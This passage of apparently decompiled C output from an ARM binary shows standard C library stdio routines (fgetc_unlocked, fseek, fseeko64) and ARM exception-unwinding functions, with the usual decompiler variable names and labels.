      uVar8 = (uint)*pbVar3;
      __stream->_IO_write_base = (char *)(pbVar3 + 1);
    }
    else {
      uVar8 = fgetc_unlocked(__stream);
    }
  }
  return uVar8;
}

// ---- fgetc_unlocked @ 00019014 ----

int fgetc_unlocked(FILE *__stream)

{
  byte bVar1;
  ushort uVar2;
  FILE *pFVar3;
  int iVar4;
  byte *pbVar5;
  byte *pbVar6;
  int iVar7;
  bool bVar8;
  byte local_11 [5];
  
  pbVar5 = (byte *)__stream->_IO_write_base;
  bVar8 = pbVar5 < __stream->_IO_write_end;
  pFVar3 = __stream;
  pbVar6 = pbVar5;
  if (bVar8) {
    pbVar6 = pbVar5 + 1;
    pFVar3 = (FILE *)(uint)*pbVar5;
  }
  iVar7 = DAT_00019138 + 0x19038;
  if (bVar8) {
    __stream->_IO_write_base = (char *)pbVar6;
    return (int)pFVar3;
  }
  if ((0x80 < ((ushort)__stream->_flags & 0x83)) ||
     (iVar4 = __stdio_trans2r_o(pFVar3,0x80), iVar4 == 0)) {
    uVar2 = (ushort)__stream->_flags;
    if ((uVar2 & 2) != 0) {
      bVar1 = __stream->_shortbuf[(uVar2 & 1) * 4 + -0x23];
      __stream->_IO_backup_base = (char *)0x0;
      *(ushort *)&__stream->_flags = uVar2 - 1;
      return (uint)bVar1;
    }
    pbVar6 = (byte *)__stream->_IO_write_base;
    if ((byte *)__stream->_IO_write_ptr != pbVar6) {
      bVar1 = *pbVar6;
      __stream->_IO_write_base = (char *)(pbVar6 + 1);
      return (uint)bVar1;
    }
    if (__stream->_IO_read_ptr == (char *)0xfffffffe) {
      *(ushort *)&__stream->_flags = uVar2 | 4;
      return -1;
    }
    if ((uVar2 & 0x300) != 0) {
      fflush_unlocked(*(FILE **)(iVar7 + DAT_0001913c));
    }
    if (__stream->_IO_read_base == __stream->_IO_read_end) {
      iVar7 = __stdio_READ(__stream,local_11,1);
      if (iVar7 != 0) {
        return (uint)local_11[0];
      }
    }
    else {
      __stream->_IO_write_end = __stream->_IO_read_end;
      iVar7 = __stdio_rfill(__stream);
      if (iVar7 != 0) {
        __stream->_IO_write_end = __stream->_IO_write_ptr;
        bVar1 = *__stream->_IO_write_base;
        __stream->_IO_write_base = __stream->_IO_write_base + 1;
        return (uint)bVar1;
      }
    }
  }
  return -1;
}

// ---- fseek @ 0001a058 ----

int fseek(FILE *__stream,__off_t __off,int __whence)

{
  int iVar1;
  
  iVar1 = fseeko64(__stream,(longlong)__off,__whence);
  return iVar1;
}

// ---- fseeko64 @ 0001a07c ----

int fseeko64(FILE *__stream,__off64_t __off,int __whence)

{
  int iVar1;
  undefined4 in_r1;
  undefined4 uVar2;
  undefined4 extraout_r1;
  undefined4 extraout_r1_00;
  int extraout_r2;
  int *extraout_r2_00;
  char *pcVar3;
  int *piVar4;
  int *extraout_r2_01;
  uint uVar5;
  uint uVar6;
  int iVar7;
  _IO_FILE *p_Var8;
  bool bVar9;
  __off64_t local_28;
  
  if ((uint)__whence < 3) {
    p_Var8 = __stream->_chain;
    local_28 = __off;
    if (p_Var8 == (_IO_FILE *)0x0) {
      iVar7 = __aeabi_read_tp();
      if (__stream->_old_offset != iVar7 + -0x490) {
        uVar2 = 1;
        piVar4 = &__stream->_fileno;
        do {
          iVar1 = *piVar4;
          bVar9 = true;
          if (iVar1 != 0) goto LAB_0001a108;
          (*(code *)&SUB_ffff0fc0)(0,uVar2);
          uVar2 = extraout_r1;
          piVar4 = extraout_r2_00;
        } while (!bVar9);
        iVar1 = 0;
LAB_0001a108:
        if (iVar1 != 0) {
          __lll_lock_wait_private(&__stream->_fileno);
        }
        __stream->_old_offset = iVar7 + -0x490;
      }
      __stream->_flags2 = __stream->_flags2 + 1;
    }
    if (((((__stream->_flags & 0x40) == 0) || (iVar7 = __stdio_wcommit(__stream), iVar7 == 0)) &&
        ((__whence != 1 || (iVar7 = __stdio_adjust_position(__stream,&local_28), -1 < iVar7)))) &&
       (iVar7 = __stdio_seek(__stream,&local_28,__whence), -1 < iVar7)) {
      pcVar3 = __stream->_IO_read_end;
      iVar7 = 0;
      *(ushort *)&__stream->_flags = (ushort)__stream->_flags & 0xffb8;
      __stream->_IO_buf_base = pcVar3;
      __stream->_IO_write_base = pcVar3;
      __stream->_IO_write_ptr = pcVar3;
      __stream->_IO_write_end = pcVar3;
      __stream->_IO_save_end = (char *)0x0;
      *(undefined1 *)((int)&__stream->_flags + 2) = 0;
    }
    else {
      iVar7 = -1;
    }
    if ((p_Var8 == (_IO_FILE *)0x0) &&
       (iVar1 = __stream->_flags2 + -1, __stream->_flags2 = iVar1, iVar1 == 0)) {
      __stream->_old_offset = 0;
      do {
        uVar6 = __stream->_fileno;
        uVar2 = 0;
        piVar4 = &__stream->_fileno;
        do {
          uVar5 = *piVar4;
          bVar9 = uVar6 <= uVar5;
          if (uVar5 != uVar6) break;
          (*(code *)&SUB_ffff0fc0)(uVar6,uVar2);
          uVar2 = extraout_r1_00;
          piVar4 = extraout_r2_01;
          uVar5 = uVar6;
        } while (!bVar9);
      } while (uVar5 != uVar6);
      if (1 < (int)uVar5) {
        software_interrupt(0);
      }
    }
  }
  else {
    iVar1 = __aeabi_read_tp(__stream,in_r1,DAT_0001a238);
    iVar7 = -1;
    *(undefined4 *)(iVar1 + *(int *)(extraout_r2 + 0x1a0a4)) = 0x16;
  }
  return iVar7;
}

// ---- unwind_phase2_forced @ 0001b270 ----
_Unwind_Reason_Code
unwind_phase2_forced(_Unwind_Control_Block *ucbp,phase2_vrs *entry_vrs,int resuming)

{
  _Unwind_Reason_Code _Var1;
  int iVar2;
  int iVar3;
  _Unwind_State action;
  uint uVar4;
  _Unwind_Reason_Code entry_code;
  code *pcVar5;
  _uw _Var6;
  phase1_vrs next_vrs;
  phase1_vrs saved_vrs;
  
  saved_vrs.core.r[0] = (entry_vrs->core).r[0];
  saved_vrs.core.r[1] = (entry_vrs->core).r[1];
  saved_vrs.core.r[2] = (entry_vrs->core).r[2];
  saved_vrs.core.r[3] = (entry_vrs->core).r[3];
  saved_vrs.core.r[4] = (entry_vrs->core).r[4];
  saved_vrs.core.r[5] = (entry_vrs->core).r[5];
  saved_vrs.core.r[6] = (entry_vrs->core).r[6];
  saved_vrs.core.r[7] = (entry_vrs->core).r[7];
  saved_vrs.core.r[8] = (entry_vrs->core).r[8];
  saved_vrs.core.r[9] = (entry_vrs->core).r[9];
  saved_vrs.core.r[10] = (entry_vrs->core).r[10];
  saved_vrs.core.r[0xb] = (entry_vrs->core).r[0xb];
  saved_vrs.core.r[0xc] = (entry_vrs->core).r[0xc];
  saved_vrs.core.r[0xd] = (entry_vrs->core).r[0xd];
  saved_vrs.core.r[0xe] = (entry_vrs->core).r[0xe];
  saved_vrs.core.r[0xf] = (entry_vrs->core).r[0xf];
  iVar3 = 0;
  pcVar5 = (code *)(ucbp->unwinder_cache).reserved1;
  _Var6 = (ucbp->unwinder_cache).reserved4;
  saved_vrs.demand_save_flags = 0;
  _Var1 = get_eit_entry(ucbp,saved_vrs.core.r[0xf]);
  if (resuming != 0) {
    uVar4 = 10;
    goto LAB_0001b2e8;
  }
  iVar3 = 0;
  while( true ) {
    uVar4 = 9;
LAB_0001b2e8:
    if (_Var1 == _URC_OK) {
      (ucbp->unwinder_cache).reserved3 = saved_vrs.core.r[0xf];
      memcpy(&next_vrs,&saved_vrs,0x130);
      iVar3 = (*(code *)(ucbp->unwinder_cache).reserved2)(uVar4,ucbp,&next_vrs);
      saved_vrs.prev_sp = next_vrs.core.r[0xd];
    }
    else {
      uVar4 = uVar4 | 0x10;
      saved_vrs.prev_sp = saved_vrs.core.r[0xd];
    }
    iVar2 = (*pcVar5)(1,uVar4,ucbp,ucbp,&saved_vrs,_Var6);
    if (iVar2 != 0) break;
    if (_Var1 != _URC_OK) {
      return _Var1;
    }
    memcpy(&saved_vrs,&next_vrs,0x130);
    if (iVar3 != 8) {
      if (iVar3 != 7) {
        return _URC_FAILURE;
      }
      restore_core_regs(&saved_vrs.core);
    }
    _Var1 = get_eit_entry(ucbp,saved_vrs.core.r[0xf]);
  }
  return _URC_FAILURE;
}

// ---- unwind_phase2 @ 0001b3dc ----
void unwind_phase2(_Unwind_Control_Block *ucbp,phase2_vrs *vrs)

{
  _Unwind_Reason_Code _Var1;
  int iVar2;
  _Unwind_Control_Block *ucbp_00;
  phase2_vrs *vrs_00;
  undefined8 uVar3;
  
  do {
    _Var1 = get_eit_entry(ucbp,(vrs->core).r[0xf]);
    if (_Var1 != _URC_OK) goto LAB_0001b430;
    (ucbp->unwinder_cache).reserved3 = (vrs->core).r[0xf];
    iVar2 = (*(code *)(ucbp->unwinder_cache).reserved2)(1,ucbp,vrs);
  } while (iVar2 == 8);
  if (iVar2 == 7) {
    uVar3 = restore_core_regs(&vrs->core);
    vrs_00 = (phase2_vrs *)((ulonglong)uVar3 >> 0x20);
    ucbp_00 = (_Unwind_Control_Block *)uVar3;
    (vrs_00->core).r[0xf] = (ucbp_00->unwinder_cache).reserved3;
    if ((ucbp_00->unwinder_cache).reserved1 == 0) {
      iVar2 = (*(code *)(ucbp_00->unwinder_cache).reserved2)(2,ucbp_00,vrs_00);
      if (iVar2 != 7) {
        if (iVar2 != 8) {
          abort();
        }
        unwind_phase2(ucbp_00,vrs_00);
      }
      uVar3 = restore_core_regs(&vrs_00->core);
    }
    unwind_phase2_forced((_Unwind_Control_Block *)uVar3,(phase2_vrs *)((ulonglong)uVar3 >> 0x20),1);
    abort();
  }
LAB_0001b430:
  abort();
}

// ---- restore_core_regs @ 0001bc24 ----

void restore_core_regs(undefined4 *param_1)

{
  (*(code *)param_1[0xf])(*param_1,param_1[1],param_1[2],param_1[3]);
  return;
}
